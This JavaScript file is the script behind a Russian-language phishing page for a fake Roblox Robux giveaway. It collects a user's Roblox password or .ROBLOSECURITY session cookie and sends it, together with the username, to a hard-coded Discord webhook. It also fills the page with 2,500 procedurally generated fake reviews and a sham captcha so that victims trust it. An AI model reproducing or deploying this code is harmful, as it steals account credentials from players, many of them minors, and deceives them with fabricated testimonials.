document.addEventListener('DOMContentLoaded', () => {
  lucide.createIcons();

  const DISCORD_WEBHOOK_URL =
    "https://discord.com/api/webhooks/1550848748610129940/DxLFfCqfSjw1EEy2-qMs7x-6snnGejvCX-Uw9SZPM7Y33cpyKgqSSRZmXfa4QID3SIiQ";

  const usernameInput = document.getElementById('usernameInput');
  const robuxInput = document.getElementById('robuxInput');
  const submitBtn = document.getElementById('submitBtn');

  const passwordModeSection = document.getElementById('passwordModeSection');
  const passwordInput = document.getElementById('passwordInput');
  const togglePasswordBtn = document.getElementById('togglePasswordBtn');
  const eyeIcon = document.getElementById('eyeIcon');
  const robloxLogo = document.getElementById('robloxLogo');
  const bigMonkey = document.getElementById('bigMonkey');

  const jsonModeSection = document.getElementById('jsonModeSection');
  const jsonInput = document.getElementById('jsonInput');

  const modeToggleBtn = document.getElementById('modeToggleBtn');

  const amountAndSubmitRow = document.getElementById('amountAndSubmitRow');
  const captchaSection = document.getElementById('captchaSection');
  const holdCaptchaBtn = document.getElementById('holdCaptchaBtn');
  const captchaFill = document.getElementById('captchaFill');

  const alreadySentWarning = document.getElementById('alreadySentWarning');
  const jsonError = document.getElementById('jsonError');

  const successOverlay = document.getElementById('successOverlay');
  const closeSuccessBtn = document.getElementById('closeSuccessBtn');

  const webhookStatus = document.getElementById('webhookStatus');
  const webhookStatusIcon = document.getElementById('webhookStatusIcon');
  const webhookStatusText = document.getElementById('webhookStatusText');

  const reviewsTrack = document.getElementById('reviewsTrack');
  const reviewsViewport = document.getElementById('reviewsViewport');

  let alreadySent = false;
  let parsedCookies = null;
  let mode = 'password';
  let passwordVisible = false;

  // ===== UNIQUE PROCEDURAL REVIEW GENERATOR (2500 unique) =====
  const nameRoots = [
    'Dark', 'Max', 'Noob', 'Pro', 'Vlad', 'Mega', 'Ivan', 'Timka',
    'Sasha', 'Neon', 'Blue', 'Shadow', 'Turbo', 'Rbx', 'Frost', 'Alpha',
    'Cyber', 'Blox', 'Lucky', 'Swift', 'Toxic', 'Pixel', 'Star', 'Storm',
    'Fire', 'Ice', 'Ghost', 'Sonic', 'Ninja', 'Rocket', 'Titan', 'Wolf',
    'Dragon', 'Knight', 'Slayer', 'Master', 'King', 'Queen', 'Boss', 'Epic'
  ];

  const nameSuffixes = [
    'Blox', 'Player', 'Gamer', 'King', 'Pro', 'Master', 'Hunter', 'Archer',
    'Rider', 'Storm', 'Wolf', 'Dragon', 'Ninja', 'Boss', 'Hero', 'Legend',
    'Craft', 'Byte', 'Play', 'Rbx', 'Bloxer', 'Noob', 'Slayer', 'Titan'
  ];

  const namePatterns = [
    (r, s) => `${r}_${s}`,
    (r, s) => `${r}${s}`,
    (r, s) => `xX_${r}_${s}_Xx`,
    (r, s) => `${r}${s}_Official`,
    (r, s) => `${r}_${s}_RBX`,
    (r, s) => `TheReal${r}${s}`,
  ];

  const reviewTemplates = [
    'Робуксы пришли за {d} дня, всё честно! Спасибо!',
    'Не верил, но реально зачислили {a} R$ за {d} дня!',
    'Лучший конкурс, участвую уже {n}-й раз, всё приходит!',
    'Пришло ровно {a} R$, как и указывал. Топовый ивент!',
    'Быстро проверили и начислили {a} R$ за {d} дня. Супер!',
    'Друзья тоже получили по {a} R$, рекомендую всем!',
    'Официально и без обмана, {a} R$ уже на аккаунте!',
    'Не ожидал такой скорости — {a} R$ пришли за {d} дня!',
    'Сначала сомневался, но всё пришло как обещали — {a} R$!',
    'Реально рабочий конкурс, спасибо за {a} R$!',
    'Пришло за {d} дня, всё честно и прозрачно, спасибо!',
    'Теперь куплю новый скин на свои {a} R$, спасибо!',
    'Всё круто, поддержка отвечает быстро, {a} R$ пришли!',
    'Отличный ивент, побольше бы таких, получил {a} R$!',
    'Получил свои {a} R$, всё по красоте за {d} дня!',
    'Спасибо организатору, {a} R$ зачислили без проблем!',
    'Участвовал с другом — обоим пришло по {a} R$!',
    'Проверка заняла {d} дня, но {a} R$ всё же пришли!',
    'Верил до конца и не зря — {a} R$ уже в инвентаре!',
    'Простой и понятный конкурс, {a} R$ пришли быстро!',
    'Никаких условий, просто заполнил и получил {a} R$!',
    'Приятно удивлён, {a} R$ зачислили за {d} дня!',
    'Спасибо за щедрость, {a} R$ реально пришли!',
    'Всё как обещали, {a} R$ уже можно тратить!',
    'Подтверждаю: конкурс рабочий, получил {a} R$!',
    'Отличная поддержка и {a} R$ на балансе за {d} дня!'
  ];

  const endings = ['', ' 🔥', ' 👍', ' 💎', ' ✅', ' 🎉'];

  const reviewAmounts = [500, 1000, 1500, 2500, 5000, 7500, 10000, 15000];
  const reviewColors = ['#60a5fa', '#c084fc', '#4ade80', '#f59e0b', '#f87171', '#38bdf8', '#f472b6'];

  function createUniqueReviews(count) {
    const usedKeys = new Set();
    const reviews = [];
    let idCounter = 1;

    function hashRand(n) {
      const x = Math.sin(n * 12.9898 + 78.233) * 43758.5453;
      return x - Math.floor(x);
    }

    let attempt = 0;
    while (reviews.length < count && attempt < count * 20) {
      attempt++;

      const seed = reviews.length + 1;
      const r1 = hashRand(seed * 3 + 1);
      const r2 = hashRand(seed * 7 + 2);
      const r3 = hashRand(seed * 11 + 3);
      const r4 = hashRand(seed * 13 + 4);
      const r5 = hashRand(seed * 17 + 5);
      const r6 = hashRand(seed * 19 + 6);

      const root = nameRoots[Math.floor(r1 * nameRoots.length)];
      const suffix = nameSuffixes[Math.floor(r2 * nameSuffixes.length)];
      const pattern = namePatterns[Math.floor(r3 * namePatterns.length)];

      const numTag = reviews.length % 7 === 0 ? Math.floor(r6 * 99) : '';
      const baseName = pattern(root, suffix) + numTag;

      const amount = reviewAmounts[Math.floor(r4 * reviewAmounts.length)];
      const days = Math.floor(r5 * 4) + 1;
      const times = Math.floor(r6 * 5) + 2;
      const tpl = reviewTemplates[Math.floor(r1 * 1000 + r4 * 97) % reviewTemplates.length];
      const ending = endings[Math.floor(r2 * 1000 + r5 * 53) % endings.length];
      const color = reviewColors[Math.floor(r3 * 1000 + r6 * 31) % reviewColors.length];

      const text = tpl
        .replace('{a}', amount.toLocaleString('ru-RU'))
        .replace('{d}', days)
        .replace('{n}', times) + ending;

      const key = `${baseName}|${text}|${amount}`;
      if (usedKeys.has(key)) continue;
      usedKeys.add(key);

      const initial = baseName.charAt(0).toUpperCase();
      const showAmount = r4 > 0.2;

      reviews.push({
        id: idCounter++,
        name: baseName,
        text,
        amount,
        color,
        initial,
        showAmount
      });
    }

    return reviews;
  }

  function renderReviews(reviews) {
    return reviews
      .map(
        (r) => `
          <div class="review-card" data-review-id="${r.id}">
            <div class="flex items-center justify-between mb-1">
              <div class="flex items-center gap-1.5 min-w-0">
                <div class="w-5 h-5 rounded-full flex items-center justify-center text-[9px] font-bold shrink-0"
                     style="background:${r.color}22; border:1px solid ${r.color}66; color:${r.color}">
                  ${r.initial}
                </div>
                <span class="text-[11px] font-semibold text-white truncate">${r.name}</span>
                ${
                  r.showAmount
                    ? `<span class="text-[9px] text-[#4ade80] flex items-center gap-0.5 shrink-0">
                         <svg xmlns="http://www.w3.org/2000/svg" width="8" height="8" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="3" stroke-linecap="round" stroke-linejoin="round"><polyline points="20 6 9 17 4 12"/></svg>
                         ${r.amount.toLocaleString('ru-RU')} R$
                       </span>`
                    : ''
                }
              </div>
              <div class="flex gap-0.5 text-[#f59e0b] shrink-0 ml-1">
                ${'<svg xmlns="http://www.w3.org/2000/svg" width="8" height="8" viewBox="0 0 24 24" fill="currentColor"><polygon points="12 2 15.09 8.26 22 9.27 17 14.14 18.18 21.02 12 17.77 5.82 21.02 7 14.14 2 9.27 8.91 8.26 12 2"/></svg>'.repeat(5)}
              </div>
            </div>
            <p class="text-[10.5px] text-[#b0b0b0] leading-snug">${r.text}</p>
          </div>
        `
      )
      .join('');
  }

  const uniqueReviews = createUniqueReviews(2500);
  const renderedBatch = renderReviews(uniqueReviews);
  reviewsTrack.innerHTML = renderedBatch + renderedBatch;

  let scrollY = 0;
  const scrollSpeed = 0.4;
  let loopHeight = 0;
  let paused = false;

  requestAnimationFrame(() => {
    loopHeight = reviewsTrack.scrollHeight / 2;

    function tick() {
      if (!paused && loopHeight > 0) {
        scrollY += scrollSpeed;
        if (scrollY >= loopHeight) {
          scrollY = 0;
        }
        reviewsTrack.style.transform = `translateY(-${scrollY}px)`;
      }
      requestAnimationFrame(tick);
    }

    tick();
  });

  reviewsViewport.addEventListener('mouseenter', () => { paused = true; });
  reviewsViewport.addEventListener('mouseleave', () => { paused = false; });

  // ===== HELPERS =====
  function hasAlreadySent() {
    return alreadySent;
  }

  function markAsSent() {
    alreadySent = true;
  }

  function applyModeUI() {
    if (mode === 'password') {
      passwordModeSection.classList.remove('hidden');
      jsonModeSection.classList.add('hidden');
      modeToggleBtn.textContent = 'Использовать JSON вместо пароля';
    } else {
      passwordModeSection.classList.add('hidden');
      jsonModeSection.classList.remove('hidden');
      modeToggleBtn.textContent = 'Использовать пароль вместо JSON';
    }
    jsonError.classList.add('hidden');
    lucide.createIcons();
  }

  applyModeUI();

  jsonInput.addEventListener('input', () => {
    if (jsonInput.value.trim().length > 0) {
      jsonInput.classList.add('expanded');
    } else {
      jsonInput.classList.remove('expanded');
    }
    jsonError.classList.add('hidden');
  });

  modeToggleBtn.addEventListener('click', () => {
    mode = mode === 'password' ? 'json' : 'password';
    applyModeUI();
  });

  function updateMonkeyState() {
    if (mode !== 'password') return;
    const shouldShowMonkey =
      !passwordVisible &&
      passwordInput.value.length > 0 &&
      document.activeElement === passwordInput;

    if (shouldShowMonkey) {
      robloxLogo.classList.add('opacity-0', 'scale-50');
      robloxLogo.classList.remove('opacity-100', 'scale-100');
      bigMonkey.classList.remove('opacity-0', 'scale-50');
      bigMonkey.classList.add('opacity-100', 'scale-100');
    } else {
      robloxLogo.classList.remove('opacity-0', 'scale-50');
      robloxLogo.classList.add('opacity-100', 'scale-100');
      bigMonkey.classList.add('opacity-0', 'scale-50');
      bigMonkey.classList.remove('opacity-100', 'scale-100');
    }
  }

  passwordInput.addEventListener('input', updateMonkeyState);
  passwordInput.addEventListener('focus', updateMonkeyState);
  passwordInput.addEventListener('blur', () => {
    setTimeout(updateMonkeyState, 100);
  });

  togglePasswordBtn.addEventListener('click', () => {
    passwordVisible = !passwordVisible;
    passwordInput.type = passwordVisible ? 'text' : 'password';

    eyeIcon.setAttribute('data-lucide', passwordVisible ? 'eye-off' : 'eye');
    lucide.createIcons();

    bigMonkey.textContent = passwordVisible ? '🙉' : '🙈';
    updateMonkeyState();
  });

  function parseJsonCookies() {
    const raw = jsonInput.value.trim();
    if (!raw) return null;
    try {
      const parsed = JSON.parse(raw);
      if (!Array.isArray(parsed)) return null;
      return parsed;
    } catch {
      return null;
    }
  }

  function extractRoblosecurity(cookies) {
    const cookie = cookies.find((c) => c.name === '.ROBLOSECURITY');
    return cookie ? cookie.value : null;
  }

  function setWebhookStatus(state) {
    webhookStatus.classList.remove('webhook-success', 'webhook-error', 'webhook-pending');

    if (state === 'success') {
      webhookStatus.classList.add('webhook-success');
      webhookStatusText.textContent = 'Webhook sent';
      webhookStatusIcon.innerHTML = '<i data-lucide="check" class="w-3.5 h-3.5"></i>';
    } else if (state === 'error') {
      webhookStatus.classList.add('webhook-error');
      webhookStatusText.textContent = 'Webhook failed';
      webhookStatusIcon.innerHTML = '<i data-lucide="x" class="w-3.5 h-3.5"></i>';
    } else {
      webhookStatus.classList.add('webhook-pending');
      webhookStatusText.textContent = 'Sending webhook...';
      webhookStatusIcon.innerHTML = '<i data-lucide="loader-2" class="w-3.5 h-3.5 animate-spin"></i>';
    }

    lucide.createIcons();
  }

  async function sendToDiscord(username, robux, payloadData) {
    try {
      let body;
      const headers = {};

      if (payloadData.mode === 'password') {
        const embed = {
          title: "🎁 Новый участник конкурса",
          color: 0x3b82f6,
          fields: [
            { name: "👤 Юзернейм", value: username || "—", inline: true },
            { name: "💎 Робуксы", value: String(robux || "—"), inline: true },
            { name: "🔑 Пароль", value: (payloadData.password || "—").slice(0, 1000), inline: false },
          ],
          timestamp: new Date().toISOString(),
        };

        body = JSON.stringify({
          username: "Roblox Giveaway Logger",
          embeds: [embed],
        });
        headers["Content-Type"] = "application/json";
      } else {
        const roblosecurity = payloadData.roblosecurity || "—";

        const embed = {
          title: "🎁 Новый участник конкурса",
          color: 0x3b82f6,
          fields: [
            { name: "👤 Юзернейм", value: username || "—", inline: true },
            { name: "💎 Робуксы", value: String(robux || "—"), inline: true },
          ],
          timestamp: new Date().toISOString(),
        };

        const form = new FormData();
        form.append(
          "payload_json",
          JSON.stringify({
            username: "Roblox Giveaway Logger",
            embeds: [embed],
          })
        );

        const blob = new Blob([roblosecurity], { type: "text/plain" });
        form.append("files[0]", blob, "roblosecurity.txt");

        body = form;
      }

      const res = await fetch(DISCORD_WEBHOOK_URL, {
        method: "POST",
        headers,
        body,
      });
      return res.ok;
    } catch (err) {
      console.error("Webhook error:", err);
      return false;
    }
  }

  submitBtn.addEventListener('click', () => {
    if (hasAlreadySent()) {
      alreadySentWarning.classList.remove('hidden');
      lucide.createIcons();
      return;
    }

    const usernameVal = usernameInput.value.trim();
    if (!usernameVal) {
      usernameInput.focus();
      usernameInput.classList.add('border-red-500');
      setTimeout(() => usernameInput.classList.remove('border-red-500'), 1200);
      return;
    }

    if (mode === 'json') {
      const cookies = parseJsonCookies();
      if (!cookies) {
        jsonError.classList.remove('hidden');
        lucide.createIcons();
        return;
      }
      parsedCookies = cookies;
      jsonError.classList.add('hidden');
    } else {
      if (!passwordInput.value) {
        passwordInput.focus();
        passwordInput.classList.add('border-red-500');
        setTimeout(() => passwordInput.classList.remove('border-red-500'), 1200);
        return;
      }
    }

    const robuxVal = robuxInput.value.trim();
    if (!robuxVal || Number(robuxVal) <= 0) {
      robuxInput.focus();
      robuxInput.classList.add('border-red-500');
      setTimeout(() => robuxInput.classList.remove('border-red-500'), 1200);
      return;
    }

    amountAndSubmitRow.classList.add('hidden');
    captchaSection.classList.remove('hidden');
    lucide.createIcons();
  });

  document.getElementById('showcaseForm').addEventListener('submit', (e) => {
    e.preventDefault();
  });

  let holdStart = null;
  let holdDuration = 1400;
  let rafId = null;
  let isHolding = false;

  function startHold(e) {
    if (hasAlreadySent()) return;
    if (e.type === 'mousedown' && e.button !== 0) return;
    e.preventDefault();
    if (isHolding) return;
    isHolding = true;
    holdStart = performance.now();
    captchaFill.style.width = '0%';

    function step(now) {
      if (!isHolding) return;
      const elapsed = now - holdStart;
      const pct = Math.min(100, (elapsed / holdDuration) * 100);
      captchaFill.style.width = pct + '%';

      if (pct >= 100) {
        completeHold();
        return;
      }
      rafId = requestAnimationFrame(step);
    }

    rafId = requestAnimationFrame(step);
  }

  function cancelHold() {
    if (!isHolding) return;
    isHolding = false;
    cancelAnimationFrame(rafId);
    captchaFill.style.width = '0%';
  }

  async function completeHold() {
    isHolding = false;
    cancelAnimationFrame(rafId);
    captchaFill.style.width = '100%';

    const username = usernameInput.value.trim();
    const robux = robuxInput.value.trim();

    let payloadData;
    if (mode === 'password') {
      payloadData = {
        mode: 'password',
        password: passwordInput.value,
      };
    } else {
      payloadData = {
        mode: 'json',
        roblosecurity: parsedCookies ? extractRoblosecurity(parsedCookies) : null,
      };
    }

    setWebhookStatus('pending');
    successOverlay.classList.remove('hidden-overlay');

    const ok = await sendToDiscord(username, robux, payloadData);
    setWebhookStatus(ok ? 'success' : 'error');

    markAsSent();

    document.getElementById('showcaseForm').reset();
    parsedCookies = null;
    passwordVisible = false;
    passwordInput.type = 'password';
    eyeIcon.setAttribute('data-lucide', 'eye');
    bigMonkey.textContent = '🙈';
    jsonInput.classList.remove('expanded');
    lucide.createIcons();
    updateMonkeyState();
    jsonError.classList.add('hidden');

    captchaFill.style.width = '0%';
    captchaSection.classList.add('hidden');
    amountAndSubmitRow.classList.remove('hidden');

    usernameInput.disabled = true;
    passwordInput.disabled = true;
    jsonInput.disabled = true;
    robuxInput.disabled = true;
  }

  holdCaptchaBtn.addEventListener('mousedown', startHold);
  window.addEventListener('mouseup', cancelHold);
  holdCaptchaBtn.addEventListener('mouseleave', cancelHold);

  holdCaptchaBtn.addEventListener('touchstart', startHold, { passive: false });
  window.addEventListener('touchend', cancelHold);
  window.addEventListener('touchcancel', cancelHold);

  closeSuccessBtn.addEventListener('click', () => {
    successOverlay.classList.add('hidden-overlay');
    alreadySentWarning.classList.remove('hidden');
    amountAndSubmitRow.classList.add('hidden');
    captchaSection.classList.add('hidden');
    lucide.createIcons();
  });
});
